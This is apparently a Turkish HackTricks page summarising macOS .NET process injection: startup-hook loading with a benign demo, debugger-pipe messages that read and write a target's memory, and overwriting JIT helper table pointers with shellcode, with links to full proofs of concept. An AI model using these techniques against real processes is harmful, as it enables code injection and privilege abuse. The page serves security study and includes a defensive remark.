# <span class="translation-source-anchor" id="macos-net-applications-injection"></span>macOS .NET Uygulama Enjeksiyonu

{{#include ../../../banners/hacktricks-training.md}}

**Bu, [https://blog.xpnsec.com/macos-injection-via-third-party-frameworks/](https://blog.xpnsec.com/macos-injection-via-third-party-frameworks/) gönderisinin özetidir. Daha fazla ayrıntı için göz atın!**<sup>[[1]](#references)</sup>

## `DOTNET_STARTUP_HOOKS`

.NET Core 3.0 ve sonraki sürümler `DOTNET_STARTUP_HOOKS` ortam değişkenini destekler. Her yol, `public static void Initialize()` yöntemine sahip global bir `StartupHook` türü içeren yönetilen bir derlemeyi belirtmelidir. Ana bilgisayar, derlemeleri yükler ve başlatıcılarını uygulamanın `Main` giriş noktasından önce eşzamanlı olarak çağırır; böylece ortamı denetleme ve okunabilir bir DLL bulundurma, ana giriş noktasından önce doğrudan kod yürütme olanağı sağlar.<sup>[[2]](#references)</sup>

```csharp
// StartupHook.cs — compile as a class-library assembly.
using System.IO;

internal class StartupHook
{
    public static void Initialize()
    {
        File.WriteAllText("/tmp/dotnet-startup-hook-executed", "executed\n");
    }
}
```

```bash
dotnet new classlib -n StartupHookPayload -f net8.0
cp StartupHook.cs StartupHookPayload/Class1.cs
dotnet build StartupHookPayload -c Release

DOTNET_STARTUP_HOOKS="$PWD/StartupHookPayload/bin/Release/net8.0/StartupHookPayload.dll" \
  dotnet /path/to/TargetApplication.dll
```

Kanca derlemesi, uygulamanın çalışma zamanı ve bağımlılıklarıyla uyumlu olmalıdır. Dizin ayırıcıları içeren göreli yollar reddedilir; mutlak bir yol veya varsayılan yükleme bağlamında çözümlenebilen bir derleme adı kullanın. Kırpılmış uygulamalarda başlangıç kancaları varsayılan olarak devre dışıdır ve özel yerel ana bilgisayarlar ortamı devralmak yerine çalışma zamanı özelliklerini doğrudan sağlayabilir.<sup>[[2]](#references)</sup>

Savunma amaçlı başlatıcılar `DOTNET_STARTUP_HOOKS` değişkenini temizlemeli, uygulama ve paylaşılan derleme yollarına güvenilmeyen yazma işlemlerini engellemeli ve kendi içinde dağıtılan ve kırpılmış dağıtımları ayrı ayrı test etmelidir.

## .NET Core Hata Ayıklama <a href="#net-core-debugging" id="net-core-debugging"></a>

### <span class="translation-source-anchor" id="establishing-a-debugging-session"></span>**Hata Ayıklama Oturumu Oluşturma** <a href="#net-core-debugging" id="net-core-debugging"></a>

.NET'te hata ayıklayıcı ile hata ayıklanan uygulama arasındaki iletişimin yönetiminden [**dbgtransportsession.cpp**](https://github.com/dotnet/runtime/blob/0633ecfb79a3b2f1e4c098d1dd0166bc1ae41739/src/coreclr/debug/shared/dbgtransportsession.cpp) sorumludur. .NET işlemi başına iki adlandırılmış kanal oluşturan bu bileşen, [dbgtransportsession.cpp#L127](https://github.com/dotnet/runtime/blob/0633ecfb79a3b2f1e4c098d1dd0166bc1ae41739/src/coreclr/debug/shared/dbgtransportsession.cpp#L127) dosyasında görülebilir; bunlar [twowaypipe.cpp#L27](https://github.com/dotnet/runtime/blob/0633ecfb79a3b2f1e4c098d1dd0166bc1ae41739/src/coreclr/debug/debug-pal/unix/twowaypipe.cpp#L27) üzerinden başlatılır. Bu kanalların sonuna **`-in`** ve **`-out`** eklenir.

Kullanıcının **`$TMPDIR`** dizinine bakarak .NET uygulamalarında hata ayıklamak için kullanılabilen hata ayıklama FIFO'ları bulunabilir.

[**DbgTransportSession::TransportWorker**](https://github.com/dotnet/runtime/blob/0633ecfb79a3b2f1e4c098d1dd0166bc1ae41739/src/coreclr/debug/shared/dbgtransportsession.cpp#L1259), hata ayıklayıcıdan gelen iletişimi yönetmekten sorumludur. Yeni bir hata ayıklama oturumu başlatmak için hata ayıklayıcı, .NET kaynak kodunda ayrıntıları verilen `MessageHeader` yapısıyla başlayan bir iletiyi `out` kanalı üzerinden göndermelidir:

```c
struct MessageHeader {
    MessageType   m_eType;        // Message type
    DWORD         m_cbDataBlock;  // Size of following data block (can be zero)
    DWORD         m_dwId;         // Message ID from sender
    DWORD         m_dwReplyId;    // Reply-to Message ID
    DWORD         m_dwLastSeenId; // Last seen Message ID by sender
    DWORD         m_dwReserved;   // Reserved for future (initialize to zero)
        union {
            struct {
                DWORD         m_dwMajorVersion;   // Requested/accepted protocol version
                DWORD         m_dwMinorVersion;
            } VersionInfo;
          ...
        } TypeSpecificData;
    BYTE          m_sMustBeZero[8];
}
```

Yeni bir oturum isteğinde bulunmak için bu yapı, ileti türü `MT_SessionRequest` ve protokol sürümü geçerli sürüm olacak şekilde doldurulur:

```c
static const DWORD kCurrentMajorVersion = 2;
static const DWORD kCurrentMinorVersion = 0;

// Configure the message type and version
sSendHeader.m_eType = MT_SessionRequest;
sSendHeader.TypeSpecificData.VersionInfo.m_dwMajorVersion = kCurrentMajorVersion;
sSendHeader.TypeSpecificData.VersionInfo.m_dwMinorVersion = kCurrentMinorVersion;
sSendHeader.m_cbDataBlock = sizeof(SessionRequestData);
```

Bu başlık daha sonra `write` sistem çağrısı kullanılarak hedefe gönderilir; ardından oturum için bir GUID içeren `sessionRequestData` yapısı gönderilir:

```c
write(wr, &sSendHeader, sizeof(MessageHeader));
memset(&sDataBlock.m_sSessionID, 9, sizeof(SessionRequestData));
write(wr, &sDataBlock, sizeof(SessionRequestData));
```

`out` kanalı üzerinden yapılan bir okuma işlemi, hata ayıklama oturumu oluşturma işleminin başarılı ya da başarısız olduğunu doğrular:

```c
read(rd, &sReceiveHeader, sizeof(MessageHeader));
```

## <span class="translation-source-anchor" id="reading-memory"></span>Belleği Okuma

Hata ayıklama oturumu oluşturulduktan sonra bellek, [`MT_ReadMemory`](https://github.com/dotnet/runtime/blob/f3a45a91441cf938765bafc795cbf4885cad8800/src/coreclr/src/debug/shared/dbgtransportsession.cpp#L1896) ileti türü kullanılarak okunabilir. readMemory işlevinde, okuma isteği göndermek ve yanıtı almak için gerekli adımlar ayrıntılı olarak açıklanmıştır:

```c
bool readMemory(void *addr, int len, unsigned char **output) {
// Allocation and initialization
...
// Write header and read response
...
// Read the memory from the debuggee
...
return true;
}
```

Eksiksiz kavram kanıtı (POC) [burada](https://gist.github.com/xpn/95eefc14918998853f6e0ab48d9f7b0b) bulunabilir.

## <span class="translation-source-anchor" id="writing-memory"></span>Belleğe Yazma

Benzer şekilde, `writeMemory` işlevi kullanılarak belleğe yazılabilir. Bu işlemde ileti türü `MT_WriteMemory` olarak ayarlanır, verinin adresi ve uzunluğu belirtilir, ardından veri gönderilir:

```c
bool writeMemory(void *addr, int len, unsigned char *input) {
// Increment IDs, set message type, and specify memory location
...
// Write header and data, then read the response
...
// Confirm memory write was successful
...
return true;
}
```

İlgili POC [burada](https://gist.github.com/xpn/7c3040a7398808747e158a25745380a5) bulunabilir.

## .NET Core Kod Yürütme <a href="#net-core-code-execution" id="net-core-code-execution"></a>

Kod yürütmek için rwx izinlerine sahip bir bellek bölgesinin belirlenmesi gerekir. Bu, vmmap -pages kullanılarak yapılabilir:

```bash
vmmap -pages [pid]
vmmap -pages 35829 | grep "rwx/rwx"
```

Bir işlev işaretçisinin üzerine yazılacak bir yer bulmak gerekir. .NET Core'da bunun için **Dinamik İşlev Tablosu (DFT)** hedeflenebilir. [`jithelpers.h`](https://github.com/dotnet/runtime/blob/6072e4d3a7a2a1493f514cdf4be75a3d56580e84/src/coreclr/src/inc/jithelpers.h) içinde ayrıntıları açıklanan bu tablo, çalışma zamanı tarafından JIT derleme yardımcı işlevleri için kullanılır.

x64 sistemlerde, `libcorclr.dll` içinde `_hlpDynamicFuncTable` simgesine yapılan bir başvuruyu bulmak için imza araması kullanılabilir.

`MT_GetDCB` hata ayıklayıcı işlevi, yardımcı bir işlevin adresi olan `m_helperRemoteStartAddr` gibi yararlı bilgiler sağlar; bu adres, işlem belleğinde `libcorclr.dll` konumunu gösterir. Ardından bu adres, DFT'yi aramaya başlamak ve bir işlev işaretçisinin üzerine kabuk kodunun adresini yazmak için kullanılır.

PowerShell'e enjeksiyon için POC kodunun tamamına [buradan](https://gist.github.com/xpn/b427998c8b3924ab1d63c89d273734b6) erişilebilir.

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Adam Chester (xpnsec) - Üçüncü Taraf Framework'leri Üzerinden macOS Enjeksiyonu](https://blog.xpnsec.com/macos-injection-via-third-party-frameworks/)
- [2] [.NET çalışma zamanı barındırma başlangıç kancası tasarımı](https://github.com/dotnet/runtime/blob/main/docs/design/features/host-startup-hook.md)

{{#include ../../../banners/hacktricks-training.md}}
